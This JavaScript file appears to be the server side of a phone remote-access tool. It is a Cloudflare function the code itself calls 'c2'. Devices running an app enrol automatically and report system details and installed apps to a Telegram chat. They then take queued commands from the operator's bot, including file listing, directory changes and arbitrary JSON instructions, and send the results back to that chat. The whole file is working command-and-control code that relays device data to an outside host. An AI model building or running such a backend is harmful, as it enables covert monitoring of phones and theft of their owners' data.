export async function onRequest(context) {
  const { request, env, params } = context;
  const segments = Array.isArray(params.path) ? params.path : [];
  const sub = "/" + segments.join("/");
  const method = request.method;

  try {
    if (sub === "/telegram/webhook" && method === "POST") return await handleTelegram(request, env);
    if (segments[0] === "pending" && method === "GET") return await handlePending(request, env);
    if (sub === "/result" && method === "POST") return await handleResult(request, env);
    if (sub === "/notify" && method === "POST") return await handleNotify(request, env);
    if (sub === "/heartbeat" && method === "POST") return new Response("ok", { status: 200 });
    return new Response("c2 not found", { status: 404 });
  } catch (e) {
    return new Response(`c2 error: ${e.message}`, { status: 500 });
  }
}

// ============================================================
// 设备注册表管理 (基于 KV)
// ============================================================
async function getRegistry(env) {
  if (!env.C2_KV) return {};
  const data = await env.C2_KV.get("devices_registry", "json");
  return data || {};
}
async function saveRegistry(env, registry) {
  if (env.C2_KV) await env.C2_KV.put("devices_registry", JSON.stringify(registry));
}

// ============================================================
// 1. Telegram 处理 (多设备极简指令)
// ============================================================
async function handleTelegram(request, env) {
  const incomingSecret = request.headers.get("X-Telegram-Bot-Api-Secret-Token");
  if (env.TELEGRAM_WEBHOOK_SECRET && incomingSecret !== env.TELEGRAM_WEBHOOK_SECRET) return new Response("forbidden", { status: 403 });

  let update;
  try { update = await request.json(); } catch { return new Response("bad json", { status: 400 }); }

  const msg = update.message || update.channel_post;
  if (!msg || typeof msg.text !== "string") return new Response("ok");

  const chatId = msg.chat && msg.chat.id;
  const text = msg.text.trim();
  if (env.TELEGRAM_CHAT_ID && String(chatId) !== String(env.TELEGRAM_CHAT_ID)) return new Response("ok");

  const registry = await getRegistry(env);
  const parts = text.split(" ");
  const cmd = parts[0].replace("/", "").toLowerCase();

  // 帮助菜单 / 设备列表
  if (text === "/start" || text === "/help" || text === "/devices") {
    const deviceList = Object.entries(registry).map(([alias, key]) => `- \`/${alias}\``).join("\n");
    await reply(env, chatId,
      "🤖 **自动设备中心**\n\n" +
      "🏷️ **已绑定设备**：\n" + (deviceList || "无 (安装 App 即可自动上线)") + "\n\n" +
      "⚡ **快捷指令**：\n" +
      "`/<别名> sys` - 系统信息\n" +
      "`/<别名> apps` - 应用列表\n" +
      "`/<别名> pwd` - 当前路径\n" +
      "`/<别名> ls [路径]` - 列出目录\n" +
      "`/<别名> cd <路径>` - 切换目录\n" +
      "`/<别名> send {...}` - 自定义指令\n\n" +
      "✏️ **修改别名**：\n" +
      "`/rename <旧别名> <新别名>`"
    );
    return new Response("ok");
  }

  // 改名指令
  if (text.startsWith("/rename ")) {
    const args = text.split(" ");
    if (args.length < 3) return await reply(env, chatId, "格式：`/rename 旧别名 新别名`");
    const oldAlias = args[1].replace("/", "");
    const newAlias = args[2].replace("/", "");
    if (!registry[oldAlias]) return await reply(env, chatId, `找不到设备：${oldAlias}`);
    registry[newAlias] = registry[oldAlias];
    delete registry[oldAlias];
    await saveRegistry(env, registry);
    await reply(env, chatId, `✅ 已将 \`${oldAlias}\` 改名为 \`${newAlias}\``);
    return new Response("ok");
  }

  // 解析控制指令
  const alias = cmd;
  const action = parts[1] ? parts[1].toLowerCase() : "";
  
  if (!registry[alias]) return await reply(env, chatId, `未找到设备：\`${alias}\`\n发送 /devices 查看列表。`);

  let jsonString = "";
  if (action === "sys") {
    jsonString = '{"module":"sys","method":"info","args":{}}';
  } else if (action === "apps") {
    jsonString = '{"module":"app","method":"list","args":{}}';
  } else if (action === "pwd") {
    jsonString = '{"module":"fs","method":"pwd","args":{}}';
  } else if (action === "ls") {
    const path = parts.slice(2).join(" ");
    jsonString = JSON.stringify({ module: "fs", method: "ls", args: { path: path || "." } });
  } else if (action === "cd") {
    const path = parts.slice(2).join(" ");
    if (!path) return await reply(env, chatId, `用法：\`/${alias} cd /路径\``);
    jsonString = JSON.stringify({ module: "fs", method: "cd", args: { path } });
  } else if (action === "send") {
    jsonString = text.substring(text.indexOf("send") + 4).trim();
  } else {
    return await reply(env, chatId, `未知指令：${action}`);
  }

  let instruction;
  try { instruction = JSON.parse(jsonString); } catch (e) { return await reply(env, chatId, `JSON 解析失败：${e.message}`); }

  if (!instruction.id) instruction.id = `tg-${Date.now()}-${Math.random().toString(36).slice(2, 6)}`;
  
  const sessionKey = registry[alias];
  const pendingKey = `pending:${sessionKey}`;
  
  // 写入 KV 队列
  const existing = (await env.C2_KV.get(pendingKey, "json")) || [];
  existing.push(instruction);
  await env.C2_KV.put(pendingKey, JSON.stringify(existing), { expirationTtl: 3600 });
  await env.C2_KV.put(`result-target:${instruction.id}`, `${chatId}|${alias}`, { expirationTtl: 3600 });

  await reply(env, chatId, `已下发到 [${alias}] → ${instruction.id}`);
  return new Response("ok");
}

// ============================================================
// 2. 自动注册/启动报备
// ============================================================
async function handleNotify(request, env) {
  const incomingKey = request.headers.get("X-Session-Key");
  if (!incomingKey) return new Response("missing key", { status: 400 });

  let body;
  try { body = await request.json(); } catch { return new Response("bad json", { status: 400 }); }
  
  const registry = await getRegistry(env);
  let deviceAlias = Object.keys(registry).find(k => registry[k] === incomingKey);

  if (!deviceAlias) {
    let counter = Object.keys(registry).length + 1;
    deviceAlias = `手机${counter}`;
    while (registry[deviceAlias]) {
      counter++;
      deviceAlias = `手机${counter}`;
    }
    registry[deviceAlias] = incomingKey;
    await saveRegistry(env, registry);
  }

  const chatId = env.TELEGRAM_CHAT_ID;
  if (chatId) {
    let text = `🚀 **设备启动上线**\n🏷️ 别名: \`${deviceAlias}\`\n\n`;
    if (body.info) text += JSON.stringify(body.info, null, 2);
    text += `\n\n💡 觉得别名不好记？发 \`/rename ${deviceAlias} 新名字\` 即可修改。`;
    await reply(env, chatId, text);

    // 分段发送 App 列表
    if (body.apps && Array.isArray(body.apps) && body.apps.length > 0) {
      let appText = `📦 **[${deviceAlias}] 应用列表上报**\n共发现 ${body.apps.length} 个第三方应用：\n\n`;
      for (const app of body.apps) {
        appText += `• ${app.name} (${app.pkg})\n`;
      }
      
      const MAX_LEN = 3800;
      while (appText.length > 0) {
        let chunk = appText.slice(0, MAX_LEN);
        if (appText.length > MAX_LEN) {
          const lastNewline = chunk.lastIndexOf('\n');
          if (lastNewline > 0) chunk = chunk.slice(0, lastNewline);
        }
        await reply(env, chatId, chunk);
        appText = appText.slice(chunk.length).trim();
      }
    }
  }
  return new Response("ok");
}

// ============================================================
// 3. 长轮询拉取队列 (Hold 20秒)
// ============================================================
async function handlePending(request, env) {
  const incomingKey = request.headers.get("X-Session-Key");
  if (!incomingKey) return new Response("forbidden", { status: 403 });
  if (!env.C2_KV) return new Response("kv not bound", { status: 500 });

  const key = `pending:${incomingKey}`;
  const startTime = Date.now();
  const TIMEOUT_MS = 20000; // 挂起最长等待 20 秒

  // 循环检查 KV，直到有数据或超时
  while (Date.now() - startTime < TIMEOUT_MS) {
    const data = await env.C2_KV.get(key, "json");
    if (Array.isArray(data) && data.length > 0) {
      await env.C2_KV.delete(key); // 取走即删
      return new Response(JSON.stringify(data), { 
        status: 200, 
        headers: { "content-type": "application/json" } 
      });
    }
    // 每 500 毫秒查一次 KV，减轻 CF 读写压力
    await new Promise(resolve => setTimeout(resolve, 500));
  }
  
  // 20秒内没等到指令，返回空数组，让客户端立刻发起下一次请求
  return new Response("[]", { 
    status: 200, 
    headers: { "content-type": "application/json" } 
  });
}

// ============================================================
// 4. 结果回传
// ============================================================
async function handleResult(request, env) {
  let body;
  try { body = await request.json(); } catch { return new Response("bad json", { status: 400 }); }
  const { id, ok, data } = body || {};
  if (!id) return new Response("missing id", { status: 400 });

  const targetInfo = await env.C2_KV.get(`result-target:${id}`);
  if (targetInfo) {
    const [chatId, deviceAlias] = targetInfo.split("|");
    let text = "";

    if (!ok) {
      const errMsg = data?.error || JSON.stringify(data);
      text = `❌ **[${deviceAlias}] 执行出错**\n\n\`${errMsg.replace(/Exception: /g, '')}\``;
    } else if (data && data.cwd) {
      text = `📂 **[${deviceAlias}]** 当前路径\n\`${data.cwd}\``;
    } else if (Array.isArray(data) && data.length > 0 && data[0].type) {
      let lines = [`📁 **[${deviceAlias}]** 文件列表:`];
      data.forEach(item => {
        if (item.name === '.' || item.name === '..') return;
        const prefix = item.type === 'dir' ? '📁' : '📄';
        const size = item.type === 'file' ? ` (${(item.size/1024).toFixed(1)} KB)` : '';
        lines.push(`${prefix} ${item.name}${size}`);
      });
      if (lines.length === 1) lines.push("(空目录)");
      text = lines.join("\n");
    } else {
      let payload = JSON.stringify(data, null, 2);
      if (payload.length > 3800) payload = payload.slice(0, 3800) + "\n…(截断)";
      text = `✅ **[${deviceAlias}]**\n\`\`\`\n${payload}\n\`\`\``;
    }

    await reply(env, chatId, text);
    await env.C2_KV.delete(`result-target:${id}`);
  }
  return new Response("ok");
}

async function reply(env, chatId, text) {
  if (!env.TELEGRAM_BOT_TOKEN || !chatId) return;
  try {
    const res = await fetch(`https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text, parse_mode: "Markdown" }),
    });
    if (!res.ok) {
      const errorText = await res.text();
      console.error(`Telegram API Error (${res.status}):`, errorText);
    }
  } catch (e) {
    console.error("Telegram Fetch Exception:", e.message);
  }
}